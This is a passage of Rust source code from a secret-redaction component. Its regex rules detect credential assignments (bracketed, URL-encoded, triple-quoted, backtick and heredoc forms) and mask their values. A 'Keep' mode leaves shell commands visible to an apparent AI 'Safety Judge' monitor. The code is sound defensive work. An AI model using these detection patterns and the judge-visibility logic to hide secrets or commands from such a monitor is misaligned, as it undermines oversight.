    Regex::new(concat!(
        r"(?i)(",
        credential_start!(),
        r#"([a-z0-9_.-]+)((?:\[(?:\\*["'][^"'\r\n\[\]]+\\*["']|[^\]\r\n\[\]=]+)\])+)[ \t]*((?::=|=>|\+=|\|\|=|\?\?=|=|:))[ \t]*)((?:"#,
        bs_line_cont!(),
        r#"+)?(?:"#,
        quoted_concat_value_alt!(),
        r#"|\\"[^"\r\n]*?\\"|(?:[rR][bBfF]|[bBfF][rR]|[rRbBuUfF])?(?:"(?:[^"\\\r\n]|\\(?:\r?\n|.))*"|'(?:[^'\\\r\n]|\\\r?\n|\\)*')|"#,
        bare_val_keep!(),
        r"))",
    ))
    .expect("static bracketed secret keep rule")
});

/// URL-encoded bracket-indexed secret assignments (`auth%5Btoken%5D=VAL`,
/// `auth%5Bapi_key%5D%3DVAL`, `user%5Bcredentials%5D%5Bsecret%5D=VAL`,
/// NEW-H39-01 / V2-H6).
static URLENCODED_BRACKETED_SECRET_RULE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)(",
        credential_start!(),
        r#"([a-z0-9_.-]+)((?:%5b(?:[^%&"'\s\[\]=]|%(?:[0-46-9a-f][0-9a-f]|5[0-9acef]))+%5d)+)[ \t]*((?::=|=>|\+=|\|\|=|\?\?=|=|:|%3d|%3a))[ \t]*)((?:"#,
        bs_line_cont!(),
        r#"+)?(?:"#,
        quoted_concat_value_alt!(),
        r#"|\\"[^"\r\n]*?\\"|(?:[rR][bBfF]|[bBfF][rR]|[rRbBuUfF])?(?:"(?:[^"\\\r\n]|\\(?:\r?\n|.))*"|'(?:[^'\\\r\n]|\\\r?\n|\\)*')|"#,
        bare_val_mask!(),
        r"))",
    ))
    .expect("static urlencoded bracketed secret rule")
});

/// Judge-surface (`Operators::Keep`) variant of [`URLENCODED_BRACKETED_SECRET_RULE`].
static URLENCODED_BRACKETED_SECRET_RULE_KEEP: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)(",
        credential_start!(),
        r#"([a-z0-9_.-]+)((?:%5b(?:[^%&"'\s\[\]=]|%(?:[0-46-9a-f][0-9a-f]|5[0-9acef]))+%5d)+)[ \t]*((?::=|=>|\+=|\|\|=|\?\?=|=|:|%3d|%3a))[ \t]*)((?:"#,
        bs_line_cont!(),
        r#"+)?(?:"#,
        quoted_concat_value_alt!(),
        r#"|\\"[^"\r\n]*?\\"|(?:[rR][bBfF]|[bBfF][rR]|[rRbBuUfF])?(?:"(?:[^"\\\r\n]|\\(?:\r?\n|.))*"|'(?:[^'\\\r\n]|\\\r?\n|\\)*')|"#,
        bare_val_keep!(),
        r"))",
    ))
    .expect("static urlencoded bracketed secret keep rule")
});

/// Opening of a triple-quoted secret assignment (`"""`, `'''`, or JSON-escaped
/// `\"\"\"`, with optional Python prefix, NEW-H39-02).
static TRIPLE_QUOTE_FIELD_OPEN: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r#"(?i)(?:\\*["']([a-z0-9_.-]+(?:[ \t]+[a-z0-9_.-]+){0,2})\\*["']|"#,
        credential_start!(),
        r#"([a-z0-9_.-]+(?:\[(?:\\*["'][^"'\r\n\[\]]+\\*["']|[^\]\r\n\[\]=]+)\])+|[a-z0-9_.-]+|(?:api|access|secret|private|signing|encryption|master)[ \t]+key|(?:auth|access|refresh|session|bearer|csrf|reset|api)[ \t]+token|client[ \t]+secret|pass[ \t]+word))[ \t]*((?::=|=>|\+=|\|\|=|\?\?=|=|:))[ \t]*((?:[rR][bBfF]|[bBfF][rR]|[rRbBuUfF])?(\\"\\"\\"|"""|'''))"#,
    ))
    .expect("static triple quote field open")
});

/// Opening of a backtick-quoted secret assignment (`` api_key = `...` ``, NEW-H39-02).
static BACKTICK_FIELD_OPEN: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r#"(?i)(?:\\*["']([a-z0-9_.-]+(?:[ \t]+[a-z0-9_.-]+){0,2})\\*["']|"#,
        credential_start!(),
        r#"([a-z0-9_.-]+(?:\[(?:\\*["'][^"'\r\n\[\]]+\\*["']|[^\]\r\n\[\]=]+)\])+|[a-z0-9_.-]+|(?:api|access|secret|private|signing|encryption|master)[ \t]+key|(?:auth|access|refresh|session|bearer|csrf|reset|api)[ \t]+token|client[ \t]+secret|pass[ \t]+word))[ \t]*((?::=|=>|\+=|\|\|=|\?\?=|=|:))[ \t]*(`)"#,
    ))
    .expect("static backtick field open")
});

/// Heredoc secret assignment header line (`api_key = <<EOF`, `secret: <<-'END'`, NEW-H39-02).
static HEREDOC_ASSIGN_HEADER: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r#"(?i)(?:\\*["']([a-z0-9_.-]+(?:[ \t]+[a-z0-9_.-]+){0,2})\\*["']|"#,
        credential_start!(),
        r#"([a-z0-9_.-]+(?:\[(?:\\*["'][^"'\r\n\[\]]+\\*["']|[^\]\r\n\[\]=]+)\])+|[a-z0-9_.-]+|(?:api|access|secret|private|signing|encryption|master)[ \t]+key|(?:auth|access|refresh|session|bearer|csrf|reset|api)[ \t]+token|client[ \t]+secret|pass[ \t]+word))[ \t]*((?::=|=>|\+=|\|\|=|\?\?=|=|:))[ \t]*<<-?[ \t]*(\\*["'])?([A-Za-z_][A-Za-z0-9_]*)(?:\\*["'])?[ \t]*$"#,
    ))
    .expect("static heredoc assign header")
});

fn is_sensitive_field_name_ctx(key: &str, context: &RedactionContext) -> bool {
    is_sensitive_key(key, context)
        || quoted_fields::masks_field(key, quoted_fields::ValueKind::Text, context)
}

fn strip_key_quotes(raw: &str) -> &str {
    let mut s = raw.trim_matches([' ', '\t']);
    if s.len() >= 4
        && (s.starts_with("\\\"") && s.ends_with("\\\"")
            || s.starts_with("\\'") && s.ends_with("\\'"))
    {
        s = &s[2..s.len() - 2];
    } else if s.len() >= 2
        && ((s.starts_with('"') && s.ends_with('"')) || (s.starts_with('\'') && s.ends_with('\'')))
    {
        s = &s[1..s.len() - 1];
    }
    s.trim_matches([' ', '\t'])
}

fn is_sensitive_segment_for_mode(
    raw_seg: &str,
    context: &RedactionContext,
    operators: Operators,
) -> bool {
    let seg = strip_key_quotes(raw_seg);
    if seg.is_empty() || should_skip_secret_field_key(seg) {
        return false;
    }
    if operators == Operators::Keep && crate::secret_corpus::is_excluded_judge_name(seg) {
        return false;
    }
    is_sensitive_field_name_ctx(seg, context)
}

fn is_sensitive_bracketed_key_expr(
    outer: &str,
    raw_brackets: &str,
    context: &RedactionContext,
    operators: Operators,
) -> bool {
    if is_sensitive_segment_for_mode(outer, context, operators) {
        return true;
    }
    let bytes = raw_brackets.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'[' {
            let start = i + 1;
            if let Some(rel_end) = raw_brackets[start..].find(']') {
                let seg = &raw_brackets[start..start + rel_end];
                if is_sensitive_segment_for_mode(seg, context, operators) {
                    return true;
                }
                i = start + rel_end + 1;
                continue;
            }
            break;
        }
        i += 1;
    }
    false
}

fn percent_decode_ascii(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'%'
            && i + 2 < bytes.len()
            && let (Some(hi), Some(lo)) = (hex_nibble(bytes[i + 1]), hex_nibble(bytes[i + 2]))
        {
            let byte = (hi << 4) | lo;
            if byte.is_ascii() {
                out.push(byte);
                i += 3;
                continue;
            }
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8(out).unwrap_or_else(|_| input.to_owned())
}

fn is_sensitive_urlencoded_bracketed_key(
    outer: &str,
    raw_encoded_brackets: &str,
    context: &RedactionContext,
    operators: Operators,
) -> bool {
    let decoded_outer = percent_decode_ascii(outer);
    if is_sensitive_segment_for_mode(&decoded_outer, context, operators) {
        return true;
    }
    let bytes = raw_encoded_brackets.as_bytes();
    let mut i = 0usize;
    while i + 2 < bytes.len() {
        if bytes[i] == b'%' && bytes[i + 1] == b'5' && matches!(bytes[i + 2], b'b' | b'B') {
            let seg_start = i + 3;
            let mut j = seg_start;
            let mut seg_end = None;
            while j + 2 < bytes.len() {
                if bytes[j] == b'%' && bytes[j + 1] == b'5' && matches!(bytes[j + 2], b'd' | b'D') {
                    seg_end = Some(j);
                    break;
                }
                j += 1;
            }
            if let Some(end) = seg_end {
                let decoded = percent_decode_ascii(&raw_encoded_brackets[seg_start..end]);
                if is_sensitive_segment_for_mode(&decoded, context, operators) {
                    return true;
                }
                i = end + 3;
                continue;
            }
            break;
        }
        i += 1;
    }
    false
}

fn is_sensitive_multiline_key(
    raw_key: &str,
    context: &RedactionContext,
    operators: Operators,
) -> bool {
    if let Some(bracket_idx) = raw_key.find('[') {
        is_sensitive_bracketed_key_expr(
            &raw_key[..bracket_idx],
            &raw_key[bracket_idx..],
            context,
            operators,
        )
    } else {
        is_sensitive_segment_for_mode(raw_key, context, operators)
    }
}

fn mask_bracketed_assignment_with_rule(
    text: &str,
    rule: &Regex,
    operators: Operators,
    key_is_sensitive: impl Fn(&str, &str) -> bool,
) -> String {
    let mut scan = QuoteScan::default();
    rule.replace_all(text, |caps: &regex::Captures<'_>| {
        let prefix = &caps[1];
        let outer = &caps[2];
        let brackets = &caps[3];
        let Some(sep_m) = caps.get(4) else {
            return caps[0].to_owned();
        };
        if sep_m.as_str() == "=" && text.as_bytes().get(sep_m.end()) == Some(&b'=') {
            return caps[0].to_owned();
        }
        if !key_is_sensitive(outer, brackets) {
            return caps[0].to_owned();
        }
        let raw_val = &caps[5];
        let core_val = strip_leading_bs_continuations(raw_val);
        let (open, inner, _, single_quoted) = split_value_quotes(core_val);
        let quoted = !open.is_empty();
        // On bare values, give back trailing backslashes (e.g. before a
        // carrying JSON string's `\"`) so the outer JSON string stays valid.
        let (trimmed_raw, trailing_bs) = if quoted {
            (core_val, "")
        } else {
            let trimmed = core_val.trim_end_matches('\\');
            (trimmed, &core_val[trimmed.len()..])
        };
        let (effective_inner, trailing_parens) = if quoted {
            (inner, "")
        } else {
            crate::judge_mask::trim_unbalanced_trailing_parens(trimmed_raw)
        };
        if effective_inner.is_empty() || crate::secret_corpus::is_redaction_marker(effective_inner)
        {
            return caps[0].to_owned();
        }
        match operators {
            Operators::Mask => {
                if open == "\\\"" {
                    format!("{prefix}\\\"{MASK}\\\"")
                } else {
                    format!("{prefix}{MASK}{trailing_bs}")
                }
            }
            Operators::Keep => {
                let val_end = caps.get(5).map_or(text.len(), |m| m.end());
                let suffix_len = trailing_parens.len() + trailing_bs.len();
                let trailing = &text[val_end - suffix_len..];
                let effective_raw = &core_val[..core_val.len() - suffix_len];
                if blank_quoted(core_val)
                    || crate::secret_corpus::looks_like_path_or_url(effective_inner)
                    || crate::judge_mask::contains_shell_expression(effective_inner, single_quoted)
                    || crate::judge_mask::is_benign_python_prefixed_literal(effective_raw)
                    || crate::secret_corpus::is_judge_regex_value_fragment(
                        effective_inner,
                        quoted,
                        trailing,
                    )
                    || (!quoted
                        && crate::judge_mask::is_code_expression_rhs(effective_inner, trailing))
                {
                    return caps[0].to_owned();
                }
                let whole_start = caps.get(0).map_or(0, |m| m.start());
                let value_at = whole_start + prefix.len() + (raw_val.len() - core_val.len());
                if holds_operator(effective_raw) {
                    if opens_at_closing_quote(&mut scan, text, value_at, effective_raw) {
                        return caps[0].to_owned();
                    }
                    format!(
                        "{prefix}{}{trailing_parens}{trailing_bs}",
                        mask_segments(effective_raw)
                    )
                } else if open == "\\\"" {
                    format!("{prefix}\\\"{MASK}\\\"")
                } else {
                    format!("{prefix}{MASK}{trailing_parens}{trailing_bs}")
                }
            }
        }
    })
    .into_owned()
}

/// Mask bracket-indexed (`auth[token]=VAL`, `env['SECRET_KEY']=VAL`,
/// `user[credentials][secret]=VAL`) and URL-encoded bracketed
/// (`auth%5Btoken%5D=VAL`) secret assignments (`NEW-H39-01`).
fn mask_bracketed_secret_assignments(
    text: &str,
    context: &RedactionContext,
    operators: Operators,
) -> String {
    let mut out = if text.contains('[') && text.contains(']') && text.contains(['=', ':']) {
        let rule = match operators {
            Operators::Mask => &*BRACKETED_SECRET_RULE,
            Operators::Keep => &*BRACKETED_SECRET_RULE_KEEP,
        };
        mask_bracketed_assignment_with_rule(text, rule, operators, |outer, brackets| {
            is_sensitive_bracketed_key_expr(outer, brackets, context, operators)
        })
    } else {
        text.to_owned()
    };
    if out.contains('%')
        && (out.contains(['=', ':'])
            || out.contains("%3d")
            || out.contains("%3D")
            || out.contains("%3a")
            || out.contains("%3A"))
    {
        let rule = match operators {
            Operators::Mask => &*URLENCODED_BRACKETED_SECRET_RULE,
            Operators::Keep => &*URLENCODED_BRACKETED_SECRET_RULE_KEEP,
        };
        out = mask_bracketed_assignment_with_rule(&out, rule, operators, |outer, brackets| {
            is_sensitive_urlencoded_bracketed_key(outer, brackets, context, operators)
        });
    }
    out
}

/// Mask triple-quoted secret assignments (`"""..."""`, `'''...'''`, and
/// JSON-escaped `\"\"\"...\"\"\"`, with optional Python prefix, `NEW-H39-02`).
fn mask_triple_quoted_secret_assignments(
    text: &str,
    context: &RedactionContext,
    operators: Operators,
) -> String {
    if !(text.contains("\"\"\"") || text.contains("'''") || text.contains("\\\"\\\"\\\"")) {
        return text.to_owned();
    }
    let bytes = text.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut cursor = 0usize;
    let mut search = 0usize;
    while search < text.len()
        && let Some(caps) = TRIPLE_QUOTE_FIELD_OPEN.captures_at(text, search)
    {
        let key_m = caps.get(1).or_else(|| caps.get(2));
        let (Some(key_m), Some(sep_m), Some(val_m), Some(delim_m)) =
            (key_m, caps.get(3), caps.get(4), caps.get(5))
        else {
            break;
        };
        let val_start = val_m.start();
        let body_start = delim_m.end();
        let delim = delim_m.as_str();
        if sep_m.as_str() == "=" && bytes.get(sep_m.end()) == Some(&b'=') {
            search = body_start;
            continue;
        }
        if !is_sensitive_multiline_key(key_m.as_str(), context, operators) {
            search = body_start;
            continue;
        }

        let mut close_pos: Option<(usize, usize)> = None;
        let mut unclosed_json_end: Option<usize> = None;
        if delim == "\\\"\\\"\\\"" {
            let mut i = body_start;
            let mut backslashes = 0usize;
            while i < bytes.len() {
                if backslashes.is_multiple_of(2) && bytes[i..].starts_with(b"\\\"\\\"\\\"") {
                    close_pos = Some((i, i + 6));
                    break;
                }
                if bytes[i] == b'"' && backslashes.is_multiple_of(2) {
                    unclosed_json_end = Some(i);
                    break;
                }
                if bytes[i] == b'\\' {
                    backslashes += 1;
                    i += 1;
                } else {
                    backslashes = 0;
                    i += text[i..].chars().next().map_or(1, char::len_utf8);
                }
            }
        } else {
            let q = delim.as_bytes()[0];
            let mut i = body_start;
            while i < bytes.len() {
                if bytes[i] == b'\\' {
                    let next_len = text[i + 1..].chars().next().map_or(0, char::len_utf8);
                    i += 1 + next_len;
                    continue;
                }
                if i + 3 <= bytes.len() && bytes[i] == q && bytes[i + 1] == q && bytes[i + 2] == q {
                    close_pos = Some((i, i + 3));
                    break;
                }
                i += text[i..].chars().next().map_or(1, char::len_utf8);
            }
        }

        if let Some((inner_end, val_end)) = close_pos {
            let inner = &text[body_start..inner_end];
            let trimmed = inner.trim();
            if crate::secret_corpus::is_redaction_marker(trimmed) {
                search = val_end;
                continue;
            }
            match operators {
                Operators::Mask => {
                    out.push_str(&text[cursor..val_start]);
                    out.push_str(MASK);
                    cursor = val_end;
                    search = val_end;
                }
                Operators::Keep => {
                    if trimmed.is_empty()
                        || crate::secret_corpus::looks_like_path_or_url(trimmed)
                        || crate::judge_mask::contains_shell_expression(inner, delim == "'''")
                    {
                        search = val_end;
                        continue;
                    }
                    let replacement = if holds_operator(inner) {
                        mask_segments(inner)
                    } else {
                        MASK.to_owned()
                    };
                    out.push_str(&text[cursor..val_start]);
                    out.push_str(&replacement);
                    cursor = val_end;
                    search = val_end;
                }
            }
        } else {
            match operators {
                Operators::Mask => {
                    let end = unclosed_json_end.unwrap_or(text.len());
                    out.push_str(&text[cursor..val_start]);
                    out.push_str(MASK);
                    cursor = end;
                    search = end;
                }
                Operators::Keep => {
                    // Bound unclosed triple-quotes safely to the opening line
                    // before any newline or shell operator so trailing commands
                    // stay visible to the Safety Judge.
                    let limit = unclosed_json_end.unwrap_or(text.len());
                    let mut bound = body_start;
                    let mut backslashes = 0usize;
                    while bound < limit {
                        let b = bytes[bound];
                        if matches!(b, b'\r' | b'\n' | b';' | b'|' | b'&' | b'<' | b'>') {
                            break;
                        }
                        if delim == "\\\"\\\"\\\""
                            && b == b'\\'
                            && backslashes.is_multiple_of(2)
                            && matches!(bytes.get(bound + 1), Some(b'n' | b'r'))
                        {
                            break;
                        }
                        if b == b'\\' {
                            backslashes += 1;
                            bound += 1;
                        } else {
                            backslashes = 0;
                            bound += text[bound..].chars().next().map_or(1, char::len_utf8);
                        }
                    }
                    let line_inner = &text[body_start..bound];
                    let trimmed = line_inner.trim();
                    if !trimmed.is_empty()
                        && !crate::secret_corpus::is_redaction_marker(trimmed)
                        && !crate::secret_corpus::looks_like_path_or_url(trimmed)
                        && !crate::judge_mask::contains_shell_expression(line_inner, delim == "'''")
                    {
                        out.push_str(&text[cursor..val_start]);
                        out.push_str(MASK);
                        cursor = bound;
                    }
                    search = bound.max(body_start);
                }
            }
        }
    }
    let raw_out: Cow<'_, str> = if cursor == 0 {
        Cow::Borrowed(text)
    } else {
        out.push_str(&text[cursor..]);
        Cow::Owned(out)
    };
    if !has_confusable_chars(&raw_out) {
        return raw_out.into_owned();
    }
    let mut folded_replacements: Vec<(usize, usize, String)> = Vec::new();
    {
        let view = strip_obfuscation_and_fold_view(&raw_out);
        if !view.is_modified() {
            return raw_out.into_owned();
        }
        let folded = view.as_str();
        let fbytes = folded.as_bytes();
        let mut fsearch = 0usize;
        while fsearch < folded.len()
            && let Some(caps) = TRIPLE_QUOTE_FIELD_OPEN.captures_at(folded, fsearch)
        {
            let key_m = caps.get(1).or_else(|| caps.get(2));
            let (Some(key_m), Some(sep_m), Some(val_m), Some(delim_m)) =
                (key_m, caps.get(3), caps.get(4), caps.get(5))
            else {
                break;
            };
            let val_start = val_m.start();
            let body_start = delim_m.end();
            let delim = delim_m.as_str();
            if sep_m.as_str() == "=" && fbytes.get(sep_m.end()) == Some(&b'=') {
                fsearch = body_start;
                continue;
            }
            let (orig_k_start, orig_k_end) = view.orig_span(key_m.start(), key_m.end());
            if raw_out.get(orig_k_start..orig_k_end) == Some(key_m.as_str())
                || !is_sensitive_multiline_key(key_m.as_str(), context, operators)
            {
                fsearch = body_start;
                continue;
            }

            let mut close_pos: Option<(usize, usize)> = None;
            let mut unclosed_json_end: Option<usize> = None;
            if delim == "\\\"\\\"\\\"" {
                let mut i = body_start;
                let mut backslashes = 0usize;
                while i < fbytes.len() {
                    if backslashes.is_multiple_of(2) && fbytes[i..].starts_with(b"\\\"\\\"\\\"") {
                        close_pos = Some((i, i + 6));
                        break;
                    }
                    if fbytes[i] == b'"' && backslashes.is_multiple_of(2) {
                        unclosed_json_end = Some(i);
                        break;
                    }
                    if fbytes[i] == b'\\' {
                        backslashes += 1;
                        i += 1;
                    } else {
                        backslashes = 0;
                        i += folded[i..].chars().next().map_or(1, char::len_utf8);
                    }
                }
            } else {
                let q = delim.as_bytes()[0];
                let mut i = body_start;
                while i < fbytes.len() {
                    if fbytes[i] == b'\\' {
                        let next_len = folded[i + 1..].chars().next().map_or(0, char::len_utf8);
                        i += 1 + next_len;
                        continue;
                    }
                    if i + 3 <= fbytes.len()
                        && fbytes[i] == q
                        && fbytes[i + 1] == q
                        && fbytes[i + 2] == q
                    {
                        close_pos = Some((i, i + 3));
                        break;
                    }
                    i += folded[i..].chars().next().map_or(1, char::len_utf8);
                }
            }

            if let Some((inner_end, val_end)) = close_pos {
                let orig_inner = if body_start < inner_end {
                    let (os, oe) = view.orig_span(body_start, inner_end);
                    &raw_out[os..oe]
                } else {
                    ""
                };
                let trimmed = orig_inner.trim();
                if crate::secret_corpus::is_redaction_marker(trimmed) {
                    fsearch = val_end;
                    continue;
                }
                let (orig_v_start, orig_v_end) = view.orig_span(val_start, val_end);
                match operators {
                    Operators::Mask => {
                        if orig_v_start < orig_v_end {
                            folded_replacements.push((orig_v_start, orig_v_end, MASK.to_owned()));
                        }
                        fsearch = val_end;
                    }
                    Operators::Keep => {
                        if trimmed.is_empty()
                            || crate::secret_corpus::looks_like_path_or_url(trimmed)
                            || crate::judge_mask::contains_shell_expression(
                                orig_inner,
                                delim == "'''",
                            )
                        {
                            fsearch = val_end;
                            continue;
                        }
                        let replacement = if holds_operator(orig_inner) {
                            mask_segments(orig_inner)
                        } else {
                            MASK.to_owned()
                        };
                        if orig_v_start < orig_v_end {
                            folded_replacements.push((orig_v_start, orig_v_end, replacement));
                        }
                        fsearch = val_end;
                    }
                }
            } else {
                match operators {
                    Operators::Mask => {
                        let end = unclosed_json_end.unwrap_or(folded.len());
                        let (orig_v_start, orig_v_end) = view.orig_span(val_start, end);
                        if orig_v_start < orig_v_end {
                            folded_replacements.push((orig_v_start, orig_v_end, MASK.to_owned()));
                        }
                        fsearch = end;
                    }
                    Operators::Keep => {
                        let limit = unclosed_json_end.unwrap_or(folded.len());
                        let mut bound = body_start;
                        let mut backslashes = 0usize;
                        while bound < limit {
                            let b = fbytes[bound];
                            if matches!(b, b'\r' | b'\n' | b';' | b'|' | b'&' | b'<' | b'>') {
                                break;
                            }
                            if delim == "\\\"\\\"\\\""
                                && b == b'\\'
                                && backslashes.is_multiple_of(2)
                                && matches!(fbytes.get(bound + 1), Some(b'n' | b'r'))
                            {
                                break;
                            }
                            if b == b'\\' {
                                backslashes += 1;
                                bound += 1;
                            } else {
                                backslashes = 0;
                                bound += folded[bound..].chars().next().map_or(1, char::len_utf8);
                            }
                        }
                        let orig_line_inner = if body_start < bound {
                            let (os, oe) = view.orig_span(body_start, bound);
                            &raw_out[os..oe]
                        } else {
                            ""
                        };
                        let trimmed = orig_line_inner.trim();
                        if !trimmed.is_empty()
                            && !crate::secret_corpus::is_redaction_marker(trimmed)
                            && !crate::secret_corpus::looks_like_path_or_url(trimmed)
                            && !crate::judge_mask::contains_shell_expression(
                                orig_line_inner,
                                delim == "'''",
                            )
                        {
                            let (orig_v_start, orig_v_end) = view.orig_span(val_start, bound);
                            if orig_v_start < orig_v_end {
                                folded_replacements.push((
                                    orig_v_start,
                                    orig_v_end,
                                    MASK.to_owned(),
                                ));
                            }
                        }
                        fsearch = bound.max(body_start);
                    }
                }
            }
        }
    }
    if folded_replacements.is_empty() {
        return raw_out.into_owned();
    }
    folded_replacements.sort_unstable_by_key(|(start, end, _)| (*start, *end));
    let mut final_out = String::with_capacity(raw_out.len());
    let mut final_cursor = 0usize;
    for (start, end, replacement) in folded_replacements {
        if start < final_cursor {
            continue;
        }
        final_out.push_str(&raw_out[final_cursor..start]);
        final_out.push_str(&replacement);
        final_cursor = end;
    }
    final_out.push_str(&raw_out[final_cursor..]);
    final_out
}

/// Mask backtick-quoted secret assignments (`` api_key = `\nSECRET\n` ``,
/// `NEW-H39-02`). On Zero-Leak sinks, masks the entire backtick value; on Judge
/// surfaces (`Operators::Keep`), preserves command-substitution backticks that
/// hold shell operators, spaces, shell expressions, or paths while still
/// masking simple single-token secret values.
fn mask_backtick_secret_assignments(
    text: &str,
    context: &RedactionContext,
    operators: Operators,
) -> String {
    if !(text.contains('`') && text.contains(['=', ':'])) {
        return text.to_owned();
    }
    let bytes = text.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut cursor = 0usize;
    let mut search = 0usize;
    while search < text.len()
        && let Some(caps) = BACKTICK_FIELD_OPEN.captures_at(text, search)
    {
        let key_m = caps.get(1).or_else(|| caps.get(2));
        let (Some(key_m), Some(sep_m), Some(tick_m)) = (key_m, caps.get(3), caps.get(4)) else {
            break;
        };
        let open_start = tick_m.start();
        let is_triple = bytes[open_start..].starts_with(b"```");
        let delim_len = if is_triple { 3 } else { 1 };
        let body_start = open_start + delim_len;
        if sep_m.as_str() == "=" && bytes.get(sep_m.end()) == Some(&b'=') {
            search = body_start;
            continue;
        }
        if !is_sensitive_multiline_key(key_m.as_str(), context, operators) {
            search = body_start;
            continue;
        }

        let mut close_pos: Option<(usize, usize)> = None;
        let mut i = body_start;
        while i < bytes.len() {
            if !is_triple && bytes[i] == b'\\' && bytes.get(i + 1) == Some(&b'`') {
                i += 2;
                continue;
            }
            if is_triple {
                if i + 3 <= bytes.len() && &bytes[i..i + 3] == b"```" {
                    close_pos = Some((i, i + 3));
                    break;
                }
            } else if bytes[i] == b'`' {
                close_pos = Some((i, i + 1));
                break;
            }
            i += text[i..].chars().next().map_or(1, char::len_utf8);
        }

        if let Some((inner_end, val_end)) = close_pos {
            let inner = &text[body_start..inner_end];
            let trimmed = inner.trim();
            if trimmed.is_empty() || crate::secret_corpus::is_redaction_marker(trimmed) {
                search = val_end;
                continue;
            }
            match operators {
                Operators::Mask => {
                    out.push_str(&text[cursor..open_start]);
                    out.push_str(MASK);
                    cursor = val_end;
                    search = val_end;
                }
                Operators::Keep => {
                    let is_simple_secret = !holds_operator(trimmed)
                        && !trimmed.contains([' ', '\t'])
                        && !crate::judge_mask::contains_shell_expression(trimmed, false)
                        && !crate::secret_corpus::looks_like_path_or_url(trimmed);
                    if is_simple_secret {
                        out.push_str(&text[cursor..open_start]);
                        out.push_str(MASK);
                        cursor = val_end;
                    }
                    search = val_end;
                }
            }
        } else {
            match operators {
                Operators::Mask => {
                    if !text[body_start..].trim().is_empty() {
                        out.push_str(&text[cursor..open_start]);
                        out.push_str(MASK);
                        cursor = text.len();
                    }
                    search = text.len();
                }
                Operators::Keep => {
                    // Never swallow lines past an unclosed backtick on Judge surfaces.
                    search = body_start;
                }
            }
        }
    }
    if cursor == 0 {
        return text.to_owned();
    }
    out.push_str(&text[cursor..]);
    out
}

/// Mask heredoc secret assignment bodies (`api_key = <<EOF\nSECRET\nEOF`,
/// `secret: <<-'END'\nSECRET\nEND`, supporting both raw `\n` and JSON-escaped
/// `\n`, `NEW-H39-02`).
fn mask_heredoc_secret_assignments(
    text: &str,
    context: &RedactionContext,
    operators: Operators,
) -> String {
    if !(text.contains("<<") && (text.contains('\n') || text.contains("\\n"))) {
        return text.to_owned();
    }
    let bytes = text.as_bytes();
    let next_line = |pos: usize| -> (usize, usize, usize, bool) {
        let mut i = pos;
        let mut backslashes = 0usize;
        while i < bytes.len() {
            if bytes[i] == b'\r' {
                let next = if bytes.get(i + 1) == Some(&b'\n') {
                    i + 2
                } else {
                    i + 1
                };
                return (pos, i, next, false);
            }
            if bytes[i] == b'\n' {
                return (pos, i, i + 1, false);
            }
            if bytes[i] == b'\\' {
                if backslashes.is_multiple_of(2) {
                    if bytes.get(i + 1..i + 4) == Some(b"r\\n") {
                        return (pos, i, i + 4, true);
                    }
                    if bytes.get(i + 1) == Some(&b'n') {
                        return (pos, i, i + 2, true);
                    }
                }
                backslashes += 1;
            } else {
                backslashes = 0;
            }
            i += 1;
        }
        (pos, bytes.len(), bytes.len(), false)
    };

    let mut replacements: Vec<(usize, usize, String)> = Vec::new();
    let mut pos = 0usize;
    let mut saw_escaped = false;
    let mut active: Option<(String, bool, usize, &str)> = None;
    while pos < bytes.len() {
        let (start, content_end, next_pos, esc_line) = next_line(pos);
        if esc_line {
            saw_escaped = true;
        }
        let line = &text[start..content_end];
        if let Some((ref delim, single_quoted, body_start, line_ending)) = active {
            let trimmed = line.trim_matches([' ', '\t']);
            let closes = trimmed == delim.as_str()
                || (saw_escaped
                    && trimmed
                        .strip_prefix(delim.as_str())
                        .is_some_and(|rest| rest.starts_with('"') || rest.starts_with("\\\"")));
            if closes {
                let body_end = start;
                if body_end > body_start {
                    let body = &text[body_start..body_end];
                    let body_no_ending = body.strip_suffix(line_ending).unwrap_or(body);
                    let body_trimmed = body_no_ending.trim();
                    if !body_trimmed.is_empty()
                        && !crate::secret_corpus::is_redaction_marker(body_trimmed)
                    {
                        match operators {
                            Operators::Mask => {
                                replacements.push((
                                    body_start,
                                    body_end,
                                    format!("{MASK}{line_ending}"),
                                ));
                            }
                            Operators::Keep => {
                                if !crate::secret_corpus::looks_like_path_or_url(body_trimmed)
                                    && !crate::judge_mask::contains_shell_expression(
                                        body_trimmed,
                                        single_quoted,
                                    )
                                {
                                    let masked = if holds_operator(body_trimmed) {
                                        mask_segments(body_trimmed)
                                    } else {
                                        MASK.to_owned()
                                    };
                                    replacements.push((
                                        body_start,
                                        body_end,
                                        format!("{masked}{line_ending}"),
                                    ));
                                }
                            }
                        }
                    }
                }
                active = None;
                if next_pos == pos {
                    break;
                }
                pos = next_pos;
                continue;
            }
        } else if next_pos > content_end
            && let Some(caps) = HEREDOC_ASSIGN_HEADER.captures(line)
        {
            let key_m = caps.get(1).or_else(|| caps.get(2));
            let delim_m = caps.get(5);
            if let (Some(key_m), Some(delim_m)) = (key_m, delim_m)
                && is_sensitive_multiline_key(key_m.as_str(), context, operators)
            {
                let single_quoted = caps.get(4).is_some_and(|m| m.as_str().ends_with('\''));
                let line_ending = &text[content_end..next_pos];
                active = Some((
                    delim_m.as_str().to_owned(),
                    single_quoted,
                    next_pos,
                    line_ending,
                ));
            }
        }
        if next_pos == pos {
            break;
        }
        pos = next_pos;
    }

    if let Some((_, _, body_start, _)) = active
        && operators == Operators::Mask
        && body_start < text.len()
    {
        let tail_trimmed = text[body_start..].trim();
        if !tail_trimmed.is_empty() && !crate::secret_corpus::is_redaction_marker(tail_trimmed) {
            replacements.push((body_start, text.len(), MASK.to_owned()));
        }
    }

    if replacements.is_empty() {
        return text.to_owned();
    }
    let mut out = String::with_capacity(text.len());
    let mut cursor = 0usize;
    for (start, end, replacement) in replacements {
        if start < cursor {
            continue;
        }
